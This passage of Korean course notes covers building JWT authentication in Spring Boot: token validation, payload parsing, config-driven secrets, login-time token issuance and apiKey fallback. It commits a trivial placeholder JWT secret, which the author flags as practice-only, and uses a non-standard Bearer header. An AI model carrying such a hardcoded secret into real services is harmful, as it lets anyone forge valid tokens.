        .parseSignedClaims(jwt)           // ★ 서명이 틀리거나 만료됐으면 여기서 예외
        .getPayload();                    // ★ 통과하면 내용(Claims)

Map<String, Object> parsedPayload = new LinkedHashMap<>(claims);

assertThat(parsedPayload)
        .containsAllEntriesOf(payload);   // ★ 넣은 값이 그대로 나오는지 (iat, exp는 추가로 들어 있음)
```

### 커밋: Ut.jwt.isValid 구현 (70강)

```java
public static boolean isValid(String secret, String jwtStr) {
    SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes());

    try {
        Jwts.parser()
                .verifyWith(secretKey)
                .build()
                .parseSignedClaims(jwtStr);
    } catch (Exception e) {               // ★ 위조, 만료, 형식 오류 → 전부 false
        return false;
    }

    return true;
}
```

### 커밋: Ut.jwt.payload 구현 (71강)

```java
public static Map<String, Object> payload(String secret, String jwtStr) {
    SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes());

    try {
        return new LinkedHashMap<>(       // ★ Claims → 일반 Map
                Jwts.parser()
                        .verifyWith(secretKey)
                        .build()
                        .parseSignedClaims(jwtStr)
                        .getPayload()
        );
    } catch (Exception e) {
        return null;                      // ★ 유효하지 않으면 null
    }
}
```

테스트

```java
assertThat(Ut.jwt.isValid(secret, jwt)).isTrue();

Map<String, Object> parsedPayload = Ut.jwt.payload(secret, jwt);
assertThat(parsedPayload).containsAllEntriesOf(payload);
```

### 커밋: authTokenService.payload 구현 (72강)

```java
@Service
public class AuthTokenService {
    private final int expireSeconds = 60 * 60 * 24 * 365;     // ★ 하드코딩 값을 필드로
    private final String secret = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890";

    public String genAccessToken(Member member) { ... secret, expireSeconds ... }

    public Map<String, Object> payload(String accessToken) {
        Map<String, Object> parsedPayload = Ut.jwt.payload(secret, accessToken);

        if (parsedPayload == null) return null;

        int id = (int) parsedPayload.get("id");                // ★ 필요한 것만 골라서
        String username = (String) parsedPayload.get("username");

        return Map.of("id", id, "username", username);         // ★ iat, exp 같은 건 빼고 돌려줌
    }
}
```

- `id`를 `long`으로 넣었는데 `(int)`로 꺼냅니다. JSON에는 숫자 타입 구분이 없어서, 파싱할 때 작은 수는 `Integer`가 됩니다.

---

## 73강: 시크릿 키와 만료기간을 설정파일로

### 커밋: JWT 시크릿키와 만료기간을 설정파일에서 관리

`src/main/resources/application.yaml`

```yaml
custom:
  jwt:
    secretKey: abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789
  accessToken:
    expirationSeconds: "#{60*20}"     # ★ SpEL 식, 20분
```

`AuthTokenService` (테스트도 똑같이)

```java
@Value("${custom.accessToken.expirationSeconds}")   // ★ 설정파일 값 주입
private int expireSeconds;

@Value("${custom.jwt.secretKey}")
private String secret;
```

- 만료가 1년에서 **20분**으로 줄었습니다. 액세스 토큰은 폐기할 수 없으니 짧게 둡니다 (60강 표).
- 코드를 안 고치고 환경별로 값만 바꿀 수 있습니다.

> 이 리포는 연습용이라 시크릿 키가 그대로 커밋돼 있습니다.
> 실제 서비스라면 시크릿은 git에 안 올라가는 파일(`.gitignore`)이나 환경변수(`${JWT_SECRET}`)로 넣어야 합니다.
> 키가 새면 누구나 진짜 같은 토큰을 만들 수 있습니다.

---

## 74~75강: 로그인 때 발급, 인증에 우선 사용

### 커밋: 로그인 시 accessToken 발급 테스트 케이스 추가 (74강)

로그인 테스트에 추가된 검증

```java
.andExpect(jsonPath("$.data.accessToken").isNotEmpty())          // ★ 응답 바디에 accessToken
...
Cookie accessTokenCookie = result.getResponse().getCookie("accessToken");
assertThat(accessTokenCookie.getValue()).isNotBlank();            // ★ 쿠키로도 발급
assertThat(accessTokenCookie.getPath()).isEqualTo("/");
```

로그아웃 테스트에 추가된 검증: `accessToken` 쿠키도 값이 비고 `MaxAge 0`.

### 커밋: 로그인 시 accessToken 발급 및 쿠키 저장 (74강)

`ApiV1MemberController`

```java
public record MemberLoginResBody(
        MemberDto item,
        String apiKey,
        String accessToken                          // ★ 응답에 추가
) {
}

public RsData<MemberLoginResBody> login(...) {
    ...
    if (!member.getPassword().equals(reqBody.password()))
        throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");

    String accessToken = memberService.genAccessToken(member);   // ★ MemberService를 통해 발급

    rq.setCookie("apiKey", member.getApiKey());
    rq.setCookie("accessToken", accessToken);                    // ★ 쿠키도 2개

    return new RsData<>(
            "200-1",
            "%s님 환영합니다.".formatted(member.getName()),
            new MemberLoginResBody(
                    new MemberDto(member),
                    member.getApiKey(),
                    accessToken
            )
    );
}

@DeleteMapping("/logout")
public RsData<Void> logout() {
    rq.deleteCookie("apiKey");
    rq.deleteCookie("accessToken");                              // ★ 둘 다 삭제
    ...
}
```

`MemberService`

```java
private final AuthTokenService authTokenService;     // ★ 주입

public String genAccessToken(Member member) {
    return authTokenService.genAccessToken(member);  // ★ 위임만
}
```

`AuthTokenService`

```java
String genAccessToken(Member member) { ... }          // ★ public 제거 → 같은 패키지(service)에서만 호출 가능
Map<String, Object> payload(String accessToken) { ... }
```

**왜 AuthTokenService를 숨기나 (75강 설명)**

- 꼭 이렇게 해야 하는 건 아닙니다.
- 다른 클래스가 `AuthTokenService`의 존재를 알 필요가 없게 해서 **전체 복잡도를 낮추려는** 겁니다. 이미 다들 아는 `MemberService` 하나로 통합합니다.
- 그렇다고 기능을 전부 `MemberService`로 옮기면 **단일 책임 원칙**에 어긋나고 `MemberService`가 너무 커집니다.
- 그래서 **구현은 분리하고, 입구는 `MemberService` 하나**로 둡니다. `public`을 지워서 다른 패키지에서는 아예 못 부르게 막습니다.

### 커밋: Rq.getActor에서 accessToken을 우선 사용 (75강)

규칙: **apiKey는 필수, accessToken은 선택.**

`MemberService`

```java
public Map<String, Object> payload(String accessToken) {
    return authTokenService.payload(accessToken);
}

public Optional<Member> findById(int id) {
    return memberRepository.findById(id);
}
```

`Rq`

```java
public Member getActor() {
    String apiKey;
    String accessToken;

    String headerAuthorization = getHeader("Authorization", "");

    if (!headerAuthorization.isBlank()) {
        if (!headerAuthorization.startsWith("Bearer "))
            throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

        String[] headerAuthorizationBits = headerAuthorization.split(" ", 3);   // ★ "Bearer apiKey accessToken"

        apiKey = headerAuthorizationBits[1];
        accessToken = headerAuthorizationBits.length == 3 ? headerAuthorizationBits[2] : "";   // ★ 없으면 빈 값
    } else {
        apiKey = getCookieValue("apiKey", "");
        accessToken = getCookieValue("accessToken", "");                       // ★ 쿠키에서도
    }

    if (apiKey.isBlank())
        throw new ServiceException("401-1", "로그인 후 이용해주세요.");

    Member member = null;

    if (!accessToken.isBlank()) {                                    // ★ 1순위: accessToken
        Map<String, Object> payload = memberService.payload(accessToken);

        if (payload != null) {                                       // ★ 서명 OK + 만료 안 됨
            int id = (int) payload.get("id");
            member = memberService.findById(id) // 임시코드, 추후 DB 조회 없이 회원객체 생성할 예정
                    .orElse(null);
        }
    }

    if (member == null) {                                            // ★ 2순위: apiKey (토큰이 없거나, 만료/위조)
        member = memberService
                .findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
    }

    return member;
}
```

| 상황 | 결과 |
|---|---|
| apiKey 없음 | 401-1 |
| accessToken 유효 | 토큰의 id로 회원 (아직은 `findById` 조회) |
| accessToken 없음 / 만료 / 위조 | apiKey로 회원 조회 |
| 위 경우에서 apiKey도 틀림 | 401-3 |

- 아직은 accessToken이 유효해도 `findById`로 DB를 조회합니다. 주석대로 **임시 코드**이고, 나중에 payload 값으로 `new Member(...)`를 만들어서 DB 조회를 없앱니다.
- 헤더 형식 `Bearer {apiKey} {accessToken}`은 이 강의만의 방식입니다. 표준은 `Bearer` 뒤에 토큰 하나입니다.

### Postman 설정 (75강)

- 콜렉션 **Authorization** 탭 → Auth Type `Bearer Token`, Token에 `{{apiKey}} {{accessToken}}`
- 로그인 요청 **Scripts → Post-response**: 응답이 200일 때 `body.data.apiKey`, `body.data.accessToken`을 꺼내서 `pm.collectionVariables.set(...)`으로 저장
  - 이후 모든 요청 헤더가 자동으로 `Authorization: Bearer user1 eyJhbGciOi...`가 됩니다.

---

## 53~75강 정리

| 문제 | 해결 |
|---|---|
| 서버를 다시 켤 때마다 apiKey가 바뀌어서 테스트가 번거롭다 | 53강: 샘플 회원은 apiKey = username |
| 그걸 운영에서 하면 위험하다 | 54강: `AppConfig.isNotProd()`일 때만 |
| HttpOnly 쿠키는 JS로 못 지운다 | 55강: `DELETE /logout` → 서버가 `Max-Age=0` 쿠키 |
| Swagger에서 헤더 인증을 테스트하고 싶다 | 57강: `@SecurityScheme` + `@SecurityRequirement` |
| 쿠키 만드는 코드가 두 군데 | 59강: `deleteCookie` = `setCookie(name, null)` |
| 요청마다 apiKey로 DB 조회 | 60~63강: 서명으로 스스로 검증하는 JWT |
| JWT 만들기·검증·내용 꺼내기 | 64~72강: `Ut.jwt.toString / isValid / payload` |
| 시크릿, 만료기간이 코드에 박혀 있다 | 73강: `application.yaml` + `@Value` |
| 토큰을 실제로 쓰기 | 74~75강: 로그인 때 발급, `getActor`에서 우선 사용 |

**apiKey vs accessToken**

| | apiKey | accessToken (JWT) |
|---|---|---|
| 정체 | 랜덤 UUID | 회원정보 + 만료시간 + 서명 |
| 검증 | DB 조회 | 시크릿 키로 서명 확인 (DB 불필요) |
| 수명 | 사실상 영구 | 20분 |
| 강제 무효화 | DB에서 바꾸면 끝 | 불가능, 만료까지 기다림 |
| 역할 | 리프레시 토큰 (필수) | 빠른 인증 (선택) |

**75강 시점에 남은 숙제**

1. accessToken이 유효해도 아직 `findById`로 DB를 조회함 → payload로 `Member`를 직접 만들기
2. accessToken이 만료되면 apiKey로 인증은 되지만 **새 토큰을 주지 않음** → 자동 재발급
3. 로그아웃해도 이미 복사된 JWT는 만료 전까지 유효 → 짧은 수명으로 피해를 줄이는 중
